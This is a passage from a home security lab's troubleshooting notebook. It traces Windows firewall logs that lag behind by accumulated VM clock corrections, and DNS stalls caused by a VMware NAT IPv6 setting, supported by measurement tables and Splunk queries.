timestamp was wrong by a constant.

### What was measured

SPIDERMAN, watched across four readings of file size against the record each write appended:

| Written at | Record stamped | Offset |
| ---------- | -------------- | ------ |
| 15 Dec 15:02:19 | 6 Dec 09:45:48 | 9d 5h 16m 31s |
| 15 Dec 15:17:19 | 6 Dec 10:00:48 | 9d 5h 16m 31s |
| 15 Dec 15:18:44 | 6 Dec 10:02:07 | 9d 5h 16m 31s |

**Stable to the second.** The stamps also advanced at real-time rate: 15m 0s of record time per
15m 0s of wall clock, then 1m 19s against 1m 25s, the six-second difference being flush lag.
HYDRA-DC showed the same fault with an offset of 9d 6h 10m 11s. THEPUNISHER's file did not grow at
all while it was watched, so it is undetermined rather than cleared.

> **Settled 23 December.** THEPUNISHER had the fault as well, and was writing before its reboot: 28 of its
> records reached the index that afternoon, between 14:43 and 15:52, 9d 7h 22m behind
> ([the lag by host and day](#which-days-this-reaches-and-which-it-does-not)).

> **Corrected 22 December.** The third row is wrong by six seconds: 15:18:44 less 10:02:07 is 9d 5h 16m
> **37s**, so the offset was not stable to the second. And the six seconds are not flush lag. Security
> `4616` shows SPIDERMAN's clock corrected by **+5.205 s** at 15:18:30, between the second and third
> readings, and the log did not follow it; that accounts for them within the second the log keeps. That
> is the mechanism this section leaves open, caught in the act; [the 22 December
> section](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) has the rest.

The two offsets differ by **53m 40s**. That is consistent with the two guests having been suspended
at different moments, each log anchored to its own; it is not proof of that, since the suspend times
were not recorded.

> **Corrected 23 December.** HYDRA-DC's offset is eighteen minutes too long: it set the last record in
> the file, written at 15:05:39 (UTC+1), against the clock at 15:24:01. Its log was **9d 5h 52m**
> behind, and the two differ by about **35 minutes**. Nor is that the gap between two suspends. Each lag
> is the sum of the clock corrections since that host's own boot, and the two had booted about three
> hours apart on 6 December. See [the lag by host and
> day](#which-days-this-reaches-and-which-it-does-not).

The clocks themselves were correct. `[DateTime]::UtcNow`, read on all three within a minute, returned
`14:40:40`, `14:41:17` and `14:41:18`, agreeing with an external UTC reference. `Get-Date` on
SPIDERMAN read `15:20:47` while its log was stamping `10:00:48`.

### The mechanism is not established

Two candidates both fit every observation. The service may hold a time base computed at start and
add ticks to it. Or a buffer of log records may have survived the suspend in memory and be draining
in order, each new event displacing an older one. **Neither is asserted.** An earlier draft of this
section asserted the first, which was invention rather than measurement: a log writer would normally
read the clock per record.

> **Established 22 December, and it is the first.** The service holds a time base from its own start:
> the log runs behind by the sum of the clock corrections made since then. Security `4616` holds many of
> them and [not all](#which-days-this-reaches-and-which-it-does-not). The second candidate is refused
> twice over. On 22 December HYDRA-DC had no suspend at all, only two corrections of 9.457 and 5.793
> seconds, and its log fell that far behind, within what the log can resolve. And here, SPIDERMAN's lag
> stepped by six seconds between two readings at the moment its clock was corrected by 5.2, which a
> buffer draining in order would not do. SPIDERMAN's nine days here are the same arithmetic: seven hours
> of corrections on 6 December, then almost nine days at once when `vmtoolsd.exe` moved its clock
> forward on resume, while `mpssvc` kept counting from before. **The suspend is not the fault, it is
> only what makes the correction large.** The figures are in [the 22 December
> section](#the-fifteen-seconds-are-in-the-log-not-in-a-clock).

The practical point is that the two candidates do not differ in their remedy. A restart discharges
either, and `MpsSvc` cannot be restarted on its own because too much depends on it, so the remedy is
a reboot.

### The repair, and its verification

HYDRA-DC first, because the workstations depend on it for DNS and authentication, then both
workstations. The Splunk, sensor and Wazuh guests were deliberately left running so that they could
record the verification. Nothing else was changed: in particular a `w32tm` resynchronisation of the
DC was planned and **cancelled**, because
[the DC's hour is a time zone and not a skew](#the-instrument-that-works-is-on-the-sensor-not-the-host)
and the resynchronisation would have moved a correct clock.

| Stage | Result |
| ----- | ------ |
| HYDRA-DC, after reboot | `2026-12-15 16:50:20 DROP UDP 192.168.182.2 ... 53 ... RECEIVE`, current date, UTC+2 local as configured |
| SPIDERMAN, 445 control from THEPUNISHER | five records, `2026-12-15 15:59:45` through `16:00:00`, `sport 49767`, sequence `378537247` on all five |
| Splunk, 30 min window, all three hosts | HYDRA-DC 239, SPIDERMAN 7, THEPUNISHER 13, newest stamps `15:55:36`, `16:00:00`, `16:03:12` |

The chain is closed end to end: host writes the correct time, forwarder reads it, index places it
correctly. THEPUNISHER began writing after its reboot, which settles its undetermined state as well.
**Corrected 23 December:** it had been writing before the reboot too, with the same fault.

### What was not wrong

**There was no ingestion failure.** While this fault was being traced, the gap was read as a third
appearance of the forwarder-wedge pattern this repository documents twice already
([`config/README.md:138`](../config/README.md), and the NDR sensor on 30 October). That reading was
wrong and is recorded here so it is not re-derived. Dividing each log's size by its own measured
record length accounts for what the index holds: HYDRA-DC 358,434 bytes against 3,580 records at 100
bytes each, THEPUNISHER 59,351 against 610 at 97, SPIDERMAN 49,062 against 432 at 114 with IPv6
records lengthening the average. The forwarders had read essentially everything on disk. The data was
arriving the whole time; a query bounded by `earliest=-6h` could not see it because it was landing
nine days in the past.

> **Added 23 December.** That pattern did return a week later, on THEPUNISHER, and that time it was
> [an ingestion failure](#thepunisher-sent-no-windows-logs-for-eight-hours-and-seven-alerts-went-unanswered---22-dec-2026):
> the Windows log input had failed to start, as it had in October.

### The caveat this leaves behind

If this fault has occurred before - and the lab suspends guests routinely - then timestamps
throughout these logs are suspect, not only the ones written on 15 December. **Any firewall timestamp
in this matrix that is not corroborated by a second instrument should be read as uncertain.** Measured
since, on 23 December: [the lag by host and day](#which-days-this-reaches-and-which-it-does-not).

Two load-bearing dates survive that test and are worth naming. Phase 11's host-side records are
corroborated by Zeek
[packet for packet](#two-instruments-measured-15-december-agreeing-packet-for-packet), from a sensor
whose clock was never in question. The 10 November origin of the log is corroborated by filesystem
metadata on the adjacent `pfirewall.log.old`, which the service does not write.

> **Confirmed 22 December, from the other side.** The sensor's clock was checked that day against a
> five-minute signal and did not move, while the DC's firewall log fell [fifteen seconds
> behind](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) its own corrected clock. The phase 11
> records are firmer still: the same arithmetic predicts **zero** lag for them, because SPIDERMAN
> rebooted after its last correction of 4 December and before the phase ran.

### Two gaps in the detection estate, from one fault

**`#6` was right for a reason wider than it knew.** This matrix argues that excluding
`KRB_AP_ERR_SKEW` would suppress a real signal, and lists "a VM paused and resumed" among the causes
worth keeping. This fault is exactly that case - and it produced **no Kerberos error at all**, because
the clocks were fine and only a control log was wrong. The argument for keeping `0x25` holds; what it
does not cover is a pause-and-resume that corrupts timestamps without touching authentication. Nothing
in the estate watches for that.

**`Purple - Telemetry Gap` cannot see this class of fault**, and for a structural reason rather than a
tuning one. Its gate compares the staleness of a host's Windows channels against its other feeds, at
**host** granularity. A single input that dies, or writes the wrong time, while the rest of the host
flows normally is invisible to it. Here it would not have fired under any tuning: nothing was stale.
What the estate needs is a per-host, per-channel list of expected inputs, which is now owed twice over.

## The DC's DNS replies arrive late, and the NAT's IPv6 is the reason - measured 22 Dec 2026

The [15 December entry on default inbound Block](#default-inbound-block-applied---and-nothing-broke-that-these-checks-could-see)
left two things open: the rate at which the DC's firewall drops DNS replies, and whether those drops
cost anything. Both are answered here, and following the delay behind them led to its cause.

**48% of the DC's outbound DNS attempts had no reply within about ten seconds, and 95% of the missing
replies did arrive, between 10 and 79 seconds after the query.** The firewall drops two thirds of the
late replies and leaves the timely ones alone, so the drops are a symptom, they cost nothing, and no
allow rule is needed.

**The cause is one setting on the host.** With `natIp6Enable = 1` the VMware NAT service stopped
forwarding for a little over a minute in every five, for every guest measured and for TCP as well as
DNS. With `natIp6Enable = 0` the stalls stopped. The two faults recorded on 6 November, an IPv6 prefix
with no route out and a lossy UDP/53, are therefore one: the first causes the second.

### What was measured

The window for the DC's own traffic is 22 December, 16:40 to 17:45 (UTC+1). It covers the cold boot of
HYDRA-DC, whose DNS service started at 16:46:06. The host's VPN was off before the guests were started.
Two instruments: Zeek's `conn.log`, one row per flow, and the DC's `pfirewall.log`, one record per
dropped packet.

Configuration read on HYDRA-DC the same day: forwarder `192.168.182.2` with `Timeout 3` and
`UseRootHint True`; recursion with `Timeout 8`, `RetryInterval 3`, `AdditionalTimeout 4`. The DC
therefore asks the forwarder first and walks the root servers itself when the forwarder is silent for
three seconds.

**A late reply has a row of its own.** Zeek closes a DNS flow after about ten seconds of silence, so a
reply that comes later opens a new flow with `orig_pkts = 0`. (`dns_session_timeout` is 10 sec by
default; the sensor's own setting was not read, and the shortest lag observed is 10.01 s.) Each such
row was paired with the latest earlier query to the same server from the same port.

| On the wire, from the DC to any server on UDP/53 | Flows |
| ------------------------------------------------ | ----- |
| Answered within 1 s | 493 |
| Answered in 1 to 3 s | 38 |
| Answered in more than 3 s | 65 |
| Answered, duration not recorded | 1 |
| **No reply before the flow closed, about 10 s** | **561 of 1,158, 48.4%** |
| Late replies, each in a flow of its own | 540 |

**535 of the 540 late replies pair with a query that had gone unanswered.** Three pair with a query
that already had its answer, and two have no query in the window.

### What the firewall did, reply by reply

| Reply | Seen by Zeek | Dropped by the DC |
| ----- | ------------ | ----------------- |
| Timely | 597 | **1**, in a flow with one query and two replies |
| Late | 540 | **358** |

**The rate owed since 15 December is 359 dropped records against 1,137 replies, 32%.** It is not a
loss rate. Of the 358, 357 have their query in the window, and the soonest of them came 10.28 s after
it, past both the 3 s forwarder timeout and the 8 s recursion timeout, so the DC had stopped waiting.
Whether `AdditionalTimeout` stretches that to 12 s was not checked; if it does, only drops between
10.28 and 12 s are in question, against a median of 44 s before 17:25 and 34 s after.

Three things separately rule the firewall out as the cause of the delay:

1. **The replies are already late on the wire**, at the sensor, whatever the DC then does with them.
2. **It leaves timely replies alone**, one record against 597.
3. **The fault is older than the control.** The DC's default inbound action was `Allow` until
   10 November. On the five days with data before that, 60% of its IPv4 attempts went unanswered.

**Both readings offered on 15 December were half right.** The first is right that answers are lost to
the resolver and wrong that the firewall loses them. The second is right that the drops are harmless.
Whether another server had already supplied the same answer was not measured per name, and does not
decide it: the DC had stopped waiting either way.

### It stalls on a five-minute cycle

By the minute in which the attempt was made, modulo five:

| Minute mod 5 | Attempts | Answered within 1 s | No reply in about 10 s |
| ------------ | -------- | ------------------- | ---------------------- |
| 0 | 74 | 68 | 6 |
| **1** | **532** | 82 | **407** |
| **2** | **457** | 249 | **147** |
| 3 | 61 | 61 | 0 |
| 4 | 34 | 33 | 1 |

In minutes 3, 4 and 0 the DC's DNS is healthy: 96% of attempts are answered within a second. In
minutes 1 and 2, 56% get nothing in time, and 554 of the 561 unanswered attempts fall there.

So do 85% of all attempts, but that burst is an effect and not the trigger. Minute 0, in which the
stall begins, holds 74 attempts, close to the quiet minutes and nowhere near the 532 that follow. An
unanswered attempt is retried against another server, and that is where the rest come from.

**This is why spot checks kept disagreeing.** Of fifteen lookups run by hand on the DC, fourteen
returned in 0.03 to 0.25 s and one in 1.12 s, in the same hour in which half the attempts went
unanswered. Only their duration was recorded, not their answer. The 6 November comparison in
[`README.md`](README.md), Kali answered in 11 ms while the Windows hosts timed out, rests on probes of
the same kind and may have compared two moments rather than two systems.

### The other guests stall in the same minutes

UDP/53 attempts from each guest to any server but the DC, 1 November to 22 December. A minute counts
as stalled when five or more of the DC's own attempts in it went unanswered, so the DC's row would be
circular and is left out:

| Guest | No reply, other minutes | No reply, stalled minutes |
| ----- | ----------------------- | ------------------------- |
| THEPUNISHER | 86 of 427, 20% | 50 of 95, **53%** |
| SPIDERMAN | 57 of 697, 8% | 130 of 194, **67%** |
| `wazuh-vm`, Linux | 124 of 445, 28% | 126 of 266, **47%** |
| `192.168.182.151`, the sensor by elimination, Linux | 789 of 5,358, 15% | 606 of 1,606, **38%** |

**So the fault is not the DC's, and it is not Windows'.** Nor is it DNS alone. On 22 December from
16:50 to 19:05, in minute 1 of the cycle, 15 of 79 TCP flows to the internet had no reply, against
none of 174 in minutes 3 and 4. For DNS in the same window it was 383 of 520 against none of 934.

### The host does not stall

[One script](#the-test) ran on the host and on HYDRA-DC at the same time: a random name looked up at
`8.8.8.8` about three times a second, for eleven minutes.

| Minute (UTC) | Host, over 1 s | HYDRA-DC, over 1 s |
| ------------ | -------------- | ------------------ |
| 17:51 | 0 of 169 | 4 of 11 |
| 17:56 | 0 of 169 | **5 of 5** |
| 18:01 | 0 of 143 | **5 of 5** |
| Whole run | 5 of 1,836, longest 1.1 s | 25 of 1,227, longest 12.6 s |

A stalled lookup runs into the client's own limit of about 12 s, which is why so few complete in those
minutes. The host reaches the same server over the same uplink but not through the NAT, so the uplink
is not at fault. Zeek had seen the DC's queries on the wire during earlier stalls, so the virtual
switch was carrying traffic. What is left is the NAT service.

### The cause, with all four combinations tried

The file is `C:\ProgramData\VMware\vmnetnat.conf` on the host, VMware Workstation 25.0.0 build
24995812. The same test ran on HYDRA-DC each time, and the NAT service was restarted before each of
the last three runs:

| `natIp6Enable` | `[dns] autodetect` | Over 1 s | Stalled minutes (UTC) |
| -------------- | ------------------ | -------- | --------------------- |
| 1 | 1, as found | 25 of 1,227 | 17:51, 17:56, 18:01 |
| **0** | 0, with `8.8.8.8` and `1.1.1.1` named | 1 of 1,839 | **none**, three were due |
| 1 | 0, with the same two named | 17 of 1,343 | 18:26, 18:31, 18:36 |
| **0** | 1, **the state it was left in** | **0 of 1,843** | **none**, two were due |

**`natIp6Enable` decides it and `autodetect` does not.** Nor was it the restart, which came before
both a clean run and a stalled one.

### What sets it off

From 16:50 to the end of the last test, one address sent IPv6 to the internet:
`fd15:4ba5:5a2b:1008:3313:ec2:a55c:e33e`, over TCP to port 80 on twelve addresses, the listed ones in
`2620:2d:4000:1::` and `2620:2d:4002:1::`, which is Canonical's range. It starts at second 47 of the
five-minute cycle by the sensor's clock, and the stall starts at second 47 or 48 by the DC's. The DC's
clock [fell up to thirteen seconds behind](#the-fifteen-seconds-are-in-the-log-not-in-a-clock) between
its corrections that evening, so which comes first within the minute is not claimed. The count is
firmer: 32 cycles passed with the NAT's IPv6 on, and the address appears in 32.

That is the shape of NetworkManager's connectivity check, which runs every 300 seconds by default and
which Ubuntu points at an HTTP address. **Neither the guest nor the process was identified**, so the
trigger is known by its timing and its destination, not by name.

### The repair, and what it changes

`natIp6Enable = 0` since 22 December, 19:42 (UTC+1). It is the only line changed. The file as found is
kept beside it as `vmnetnat.conf.original`.

- **The NAT no longer advertises `fd15:4ba5:5a2b:1008::/64`**, so any path between guests over that
  prefix ends when their addresses lapse. A dual-stack run would need the setting back, and the stall
  would come back with it.
- **The setting is on the host, outside every snapshot.** A VMware upgrade or a reset of the virtual
  networks may undo it, so it belongs in the pre-flight of any run that needs the internet.
- **The evidence is short.** Five stalls were due in the two clean runs and none came. That is
  twenty-two minutes, not a day.

### It was there on every day with data

The same classification over whole days, from 1 November, for the DC's IPv4 attempts:

| Day | Attempts | No reply in about 10 s | Late replies |
| --- | -------- | ---------------------- | ------------ |
| 2 Nov | 3,587 | 51.7% | 1,788 |
| 3 Nov | 11,135 | 65.6% | 7,035 |
| 6 Nov | 7,467 | 60.3% | 4,087 |
| 7 Nov | 930 | 62.2% | 575 |
| 9 Nov | 4,274 | 54.0% | 2,293 |
| 10 Nov | 4,778 | 56.1% | 2,460 |
| 11 Nov | 2,299 | 64.0% | 1,181 |
| 13 Nov | 282 | 43.6% | 117 |
| 24 Nov | 632 | 14.4% | 96 |
| 3 Dec | 1,512 | 40.1% | 587 |
| 4 Dec | 8,229 | 27.9% | 2,171 |
| 5 Dec | 1,917 | 39.7% | 746 |
| 6 Dec | 826 | 30.0% | 245 |
| 15 Dec | 1,721 | 31.2% | 515 |
| 22 Dec, to 17:45 | 1,158 | 48.4% | 540 |

Over all fifteen days, 25,916 of 50,747 attempts had no timely reply, and 24,436 late replies were
seen. The differences between days are not read as a trend.

**The table counts IPv4 only.** Over the same period HYDRA-DC also sent 72,571 DNS attempts over IPv6,
from `fd15:4ba5:5a2b:1008:d003:b3ab:80f9:55bb`, and not one was answered.

- **Both measured runs were taken with this fault present**: the before-run on 6 November, and the
  after-run and step 8 on 4 December. No cell has been re-examined for it.
- **The 4 December fix did not reach it.** That fix took IPv6 off the Windows hosts and gave the
  workstations a second resolver. The NAT kept IPv6 on, and on 5 and 6 December the DC still had 39.7%
  and 30.0% of attempts without a timely reply.
- **The VPN is not the cause.** It was off on 4 to 6 December and on 22 December, and on for part of
  15 December. All of those days sit inside the same range.
- **The cause itself was shown on 22 December only.** The earlier days carry the same late replies, and
  the NAT was advertising the same prefix in November and on 6 December, but the five-minute cycle was
  not tabulated for them.

### The fifteen seconds are in the log, not in a clock

Pairing one packet on both instruments also measures the offset between them. The firewall log keeps
whole seconds, so a single pair bounds the offset to one second, and many pairs narrow it. The brackets
below assume the log truncates; if it rounds, both rows move by half a second and the step between them
does not change:

| Pairs | Sensor minus DC firewall log |
| ----- | ---------------------------- |
| up to 17:16 | between -0.25 and +0.14 s |
| from 17:31 | between +14.5 and +15.2 s |

The step between the two rows is **between 14.35 and 15.40 s**. Security `4616` on HYDRA-DC records two
clock corrections in that gap, both by `vmtoolsd.exe`: **+9.457 s** at 17:22:43 and **+5.793 s** at
17:25:11, **15.250 s** together, which is inside the step. On the same assumption, the two rows are
reconciled exactly if the firewall log stood 0.10 to 0.25 s ahead of the sensor before the corrections,
which the first row allows.

**The DC's clock fell behind and was put right; its firewall log fell behind with it and was not.** The
sensor's clock did not step: the five-minute check of [the section above](#what-sets-it-off) starts at
second 47.1 of the cycle in 27 of the 28 cycles from 16:50 to 19:05, across the whole step.

**So the rule is: the firewall log runs behind by the sum of the clock corrections made since the
service last started.** A reboot clears it. That settles the mechanism left open on 15 December, in
[its own section](#the-mechanism-is-not-established), and it is the same fault.

**It holds on all three hosts, in fourteen of the sixteen windows that can test it.** Splunk keeps the
time at which it indexed each record, so `_indextime - _time` measures the lag directly, record by
record. On days without a lag its median is 5 to 18 s, the ordinary trip of a record from the event to
the index. There are 33 windows of five records or more with a lag of ten minutes or more. Seven of them
arrived within a single minute and are backlogs. Ten, on the two workstations, have no list of `4616`
corrections back to the host's last boot, because those lists were read from 1 December and that boot
was earlier. Sixteen are left to test the rule. Nine match on the corrections in the index, by median:

| Host, and when the records arrived | Records | Corrections since boot | Measured | Difference |
| ---------------------------------- | ------- | ---------------------- | -------- | ---------- |
| HYDRA-DC, 13 Nov, 02:39 to 03:10 | 325 | 101,319 s | 101,320 s | +1 s |
| HYDRA-DC, 6 Dec, 14:47 to 16:15 | 71 | 29,083 s | 29,095 s | +12 s |
| HYDRA-DC, 15 Dec, 14:17 to 15:35 | 255 | 798,709 s | 798,710 s | +1 s |
| THEPUNISHER, 4 Dec, 00:28 to 01:43 | 10 | 22,620 s | 22,632 s | +12 s |
| THEPUNISHER, 4 Dec, 12:27 to 21:32 | 298 | 60,651 s | 60,663 s | +12 s |
| THEPUNISHER, 6 Dec, 14:45 to 15:58 | 15 | 32,806 s | 32,820 s | +14 s |
| THEPUNISHER, 15 Dec, 14:43 to 15:52 | 28 | 804,071 s | 804,124 s | +53 s |
| SPIDERMAN, 6 Dec, 03:08 to 03:44 | 28 | 13,799 s | 13,809 s | +10 s |
| SPIDERMAN, 15 Dec, 14:28 to 15:54 | 34 | 796,589 s | 796,589 s | 0 s |

Corrections are summed to the last minute of each window. Four windows have some inside them, HYDRA-DC's
on 13 November, SPIDERMAN's on 6 December and both workstations' on 15 December, so there the sum and
the median need not describe the same records. On 6 December that decides the row. A correction of 62 s
came at 03:44:05, in SPIDERMAN's last minute, and it is left out of the sum: the median lies below the
sum that includes it, so it describes records from before. With it, the difference would be -52 s.

Eight of the nine differ by no more than the ordinary trip. In the ninth, THEPUNISHER on 15 December,
the Windows time service was setting the clock back and `vmtoolsd.exe` forward again while the records
were being written, which may account for the rest.

**Five more match once the DC's own log is read.** On the corrections in the index these five were short
by one to 21 days. The DC's System log, read on 23 December, holds
[the corrections that Splunk never received](#which-days-this-reaches-and-which-it-does-not), and with
them every window of that host matches:

| Host, and when the records arrived | Records | Corrections since boot | Measured | Difference |
| ---------------------------------- | ------- | ---------------------- | -------- | ---------- |
| HYDRA-DC, 11 Nov, 19:27 to 20:28 | 594 | 98,038 s | 98,042 s | +4 s |
| HYDRA-DC, 24 Nov, 13:36 to 14:08 | 101 | 1,087,787 s | 1,087,799 s | +12 s |
| HYDRA-DC, 3 Dec, 15:55 to 17:56 | 446 | 1,871,252 s | 1,871,260 s | +8 s |
| HYDRA-DC, 4 Dec, 00:15 to 02:59 | 107 | 1,893,661 s | 1,893,672 s | +11 s |
| HYDRA-DC, 4 Dec, 12:27 to 19:24 | 268 | 1,921,141 s | 1,921,154 s | +13 s |

A correction of 10 s in the last minute of the first of these windows is left out, for the reason above.

**The last two do not match.** Both are from 6 December, THEPUNISHER from 02:05 to 03:44 and SPIDERMAN
from 14:45 to 15:58, and exceed their corrections by 71 s and by 1,261 s. In both, a backlog of older
records arrived in the window's first minute, which can pull a median up.

**One more was predicted before it was read.** On 22 December THEPUNISHER's firewall log ran 424 s
behind, while [none of its Windows logs were reaching the index](#thepunisher-sent-no-windows-logs-for-eight-hours-and-seven-alerts-went-unanswered---22-dec-2026).
If the rule holds, the corrections still missing had to add up to between 404 and 419 s, the lag less a
trip of 5 to 20 s. When the logs were delivered after midnight, they held one correction, of **411 s**.
The 14 records indexed before it had taken 1 to 13 s to arrive, and the 15 after it took 423 to 425 s.

**Two residuals left open on 22 December are explained.** SPIDERMAN's log had come out eleven seconds
further behind than its corrections account for, which is within the ordinary trip of a record, 12 to
13 s on that host. HYDRA-DC's had come out eighteen minutes further behind, because that figure set the
last record in the file against the current clock. Moved forward by the lag, that record was written at
15:05:39 (UTC+1), and the clock was read at 15:24:01.

**SPIDERMAN's third sample of 15 December is a test of its own.** Its lag is six seconds longer than the
second's, and a correction of **+5.205 s** at 15:18:30 local falls between them, at 15:17:19 and
15:18:44. The model moves by 5.2 s where the measurement moves by 6, which is the same step within the
second the log keeps.

**Phase 11 carried no lag.** SPIDERMAN rebooted at 16:13:35 UTC on 4 December, after its last clock
correction that day at 12:01:28 UTC, and phase 11 ran at 18:25:42 local. Its lag of 22 days had ended
with the first of five reboots that afternoon, at 16:00:57 local (UTC+1). From 16:13 to 23:29 local, 114
of its 115 firewall records reached the index in 12 s by median; one took 985 s, at 17:44, and is not
explained. Zeek and the firewall log agreeing to the second is therefore not luck, and
[the packet-for-packet agreement](#two-instruments-measured-15-december-agreeing-packet-for-packet)
stands on a second footing.

**No other figure in this section is touched by the offset.** Every lag here runs from a query to its
late reply, both on the sensor's clock, and drops are matched to replies by server and port rather than
by time.

### Which days this reaches, and which it does not

Measured by `_indextime - _time`, by the day on which the records arrived, except where a cell names
`4616`. The firewall log did not exist on any host before 10 November:

| Arrived | HYDRA-DC | THEPUNISHER | SPIDERMAN |
| ------- | -------- | ----------- | --------- |
| 10 Nov | none | none | none |
| 11 Nov, before the evening reboot | 1d 3h 14m | 1d 3h 15m | 1d 3h 16m |
| 11 Nov, from 21:56 | none | 1h 02m | 1h 03m |
| 13 Nov | 1d 4h 09m | 1d 5h 04m, then 1d 5h 19m | 1d 5h 20m |
| 24 Nov | 12d 14h 10m | 12d 15h 52m | 12d 16h 07m |
| 3 Dec | 21d 15h 48m | none | 21d 18h 09m |
| **4 Dec, step 7 by night**, 00:15 to 04:28 | 21d 22h 01m | 6h 17m | 22d 0h 30m, then 22d 1h 23m |
| **4 Dec, step 7 by day**, from 12:27 | **22d 5h 39m** | **16h 51m** | 22d 9h 12m to 16:00, then none |
| 5 Dec | none | none | none |
| 6 Dec, 02:05 to 03:44 | none | 1h 44m, from `4616` | 3h 50m |
| 6 Dec, afternoon | 8h 05m | 9h 07m | 7h 17m, from `4616` |
| 15 Dec, before the reboot | 9d 5h 52m | 9d 7h 22m | 9d 5h 16m |
| 22 Dec | up to 37.6 s, from `4616` | 7 min from 17:15 | none |

> **Corrected 23 December.** This section first gave HYDRA-DC 101,319 s, 1 day 4h 09m, through step 7.
> That was the sum of the corrections it could find, and it said that the figure assumed no suspend.
> There were several. Measured by arrival, the DC's log was **21 days 22h** behind in the night of step
> 7 and **22 days 5h 39m** in the afternoon, about nineteen times as much.

**The before-run is untouched**, because the firewall log did not exist on 6 November. It was created on
10 November, as [the bundle 3b section](#the-intended-instrument-does-not-exist-and-cannot-be-repaired)
records. **Nothing in the step 7 column rests on a lagging log either**: phase 11 is SPIDERMAN's log
after its reboot, and Zeek, and no cell cites the firewall log of HYDRA-DC or THEPUNISHER.

**The sum of `4616` in the index is not the lag, because Splunk does not hold every clock change.** Five
resumes moved the DC's clock and left nothing in the index, neither Security `4616` nor Kernel-General
`1` from the System log, which agree there on eleven corrections of a minute or more. The DC's own
System log has all five, so Windows wrote them and they were never delivered:

| On the DC (UTC+1) | Clock moved forward by |
| ----------------- | ---------------------- |
| 11 Nov, 19:25:39 | 1d 3h 13m 58s |
| 24 Nov, 13:34:49 | 11d 10h 01m 08s |
| 3 Dec, 15:53:59 | 9d 1h 37m 46s |
| **4 Dec, 00:13:36** | 6h 13m 28s |
| **4 Dec, 12:23:18** | 7h 38m 00s |

**What else was lost with them was measured, and step 7 is not touched.** Windows numbers the records of
each channel in order, so a gap between two records that arrived is a record that did not. From 16:30 on
3 December to 19:00 on 4 December, over every forwarded Windows channel of the three hosts, there are
nine gaps, and all nine are at a resume:

| Resume (UTC+1) | Records missing | First record after it |
| -------------- | --------------- | --------------------- |
| HYDRA-DC, 4 Dec 00:13:36 | 85: Security 36, Sysmon 22, TaskScheduler 21, System 6 | within 2 s |
| HYDRA-DC, 4 Dec 12:23:18 | 99: Security 46, TaskScheduler 29, Sysmon 15, System 9 | within 3 s |
| THEPUNISHER, 4 Dec 12:24:22 | 1: Application | at once |

The phases of step 7 ran from 00:36 to 03:52 and from 13:04 to 18:49, and in both spans no record is
missing on any host. SPIDERMAN lost none at the same two resumes. Why the DC did is not established, and
its other three resumes were not measured this way. The query, which can prove the same for any run:

```spl
index=* (host=HYDRA-DC OR host=THEPUNISHER OR host=SPIDERMAN) (sourcetype=WinEventLog OR sourcetype=XmlWinEventLog) earliest="12/03/2026:16:30:00" latest="12/04/2026:19:00:00"
| rex field=_raw "(?:RecordNumber=|<EventRecordID>)(?<record>\d+)"
| eval record=tonumber(record)
| dedup host source record
| sort 0 host source record
| streamstats current=f last(record) AS previous, last(_time) AS previous_time BY host source
| eval missing=record-previous-1
| where missing>0
| sort 0 -missing
| eval gap_start=strftime(previous_time,"%m-%d %H:%M:%S"), gap_end=strftime(_time,"%m-%d %H:%M:%S")
| table host source gap_start gap_end missing
```

SPIDERMAN's `4616` has the last three of the DC's suspends, as 9d 2h 02m, 6h 15m and 7h 42m; its list
was read from 1 December, so the first two were not checked. On 3 December that list holds two forward
corrections of nine days, ten minutes apart, while its lag grew by one of them, so a step back between
the two is missing there as well. SPIDERMAN's own log was not read.

The query for the lag, for all three hosts. A lag is constant between two corrections, where a backlog
arrives within a minute or two with a different delay on every record; windows of the second kind are
left out of the tables above:

```spl
index=* sourcetype=firewall earliest="11/01/2026:00:00:00"
| eval late=_indextime-_time, day=strftime(_indextime,"%m-%d"), step=round(late/1800)/2
| stats count, min(_indextime) AS first, max(_indextime) AS last, median(late) AS seconds BY host day step
| eval first=strftime(first,"%H:%M"), last=strftime(last,"%H:%M"), seconds=round(seconds)
| table host day first last count seconds
| sort host day first
```

**HYDRA-DC was 37.6 s behind three hours and a quarter after its boot on 22 December, and it grows.**
`vmtoolsd.exe` corrected the DC's clock four times in that span, by 5.8 to 13.3 s each, so that day the
DC lost about twelve seconds an hour and the log kept every one of them. On 15 December it ran for an
hour after its reboot and needed one correction, of 5.6 s, so the rate is not a constant of the machine.
The lag belongs in the pre-flight of the next run and again at its end, with the reboot that clears it.

### What is not established

- **How one guest's IPv6 connections stop the whole service.** The setting and the timing are
  measured. The mechanism inside the NAT service is not.
- **Why 182 late replies passed the firewall when 358 did not.** As far as the DNS service's own
  counter can say, they reached it and were discarded there: `Unmatched responses received` rose by 51
  between 17:25 and 17:41, while Zeek saw 45 late replies without a drop record. The dropped ones are
  later on the whole, a median of 44 s against 17 s before 17:25, but the ranges overlap, so a single
  state timeout in the firewall does not explain the split.
- **What share of names fails.** An attempt is one query to one server, and a name that fails costs
  several. The DNS service's counters give failed recursions instead: 327 of 1,636, 20%, from its
  start to 17:41.

### The queries

Pairing each late reply with its query, each drop with its late reply, and the two clocks. Field names
are translated, the logic is as run:

```spl
index=* earliest="12/22/2026:16:40:00" latest="12/22/2026:17:45:00" ((sourcetype=firewall host=HYDRA-DC "DROP UDP") OR (sourcetype=zeek source="*conn.log"))
| rex field=_raw "DROP UDP (?<fw_srv>\S+) 192\.168\.182\.135 53 (?<fw_port>\d+) "
| rex field=_raw "^(?<zts>[\d.]+)\t\S+\t192\.168\.182\.135\t(?<z_port>\d+)\t(?<z_srv>\S+)\t53\tudp\t(?:\S+\t){9}(?<op>\d+)\t\S+\t(?<rp>\d+)\t"
| eval srv=coalesce(fw_srv,z_srv), port=coalesce(fw_port,z_port)
| where isnotnull(srv)
| eval kind=case(isnotnull(fw_srv),"drop", tonumber(op)=0,"late", true(),"query"), tok=if(kind="query",zts."|".rp,null())
| sort 0 _time
| streamstats max(tok) AS q BY srv port
| eval d=split(q,"|"), t_late=if(kind="late",_time,null()), t_drop=if(kind="drop",_time,null()), lag=t_late-tonumber(mvindex(d,0)), q_rp=if(kind="late",tonumber(mvindex(d,1)),null())
| stats count(t_late) AS late, count(t_drop) AS dropped, min(t_late) AS t_late, min(t_drop) AS t_drop, max(q_rp) AS q_rp, min(lag) AS lag BY srv port
| where late>0 OR dropped>0
| eval pair=case(late>0 AND dropped>0,"late and dropped", late>0,"late, passed", true(),"dropped, not late")
| eval query=case(isnull(q_rp),"not found", q_rp=0,"unanswered", true(),"already answered")
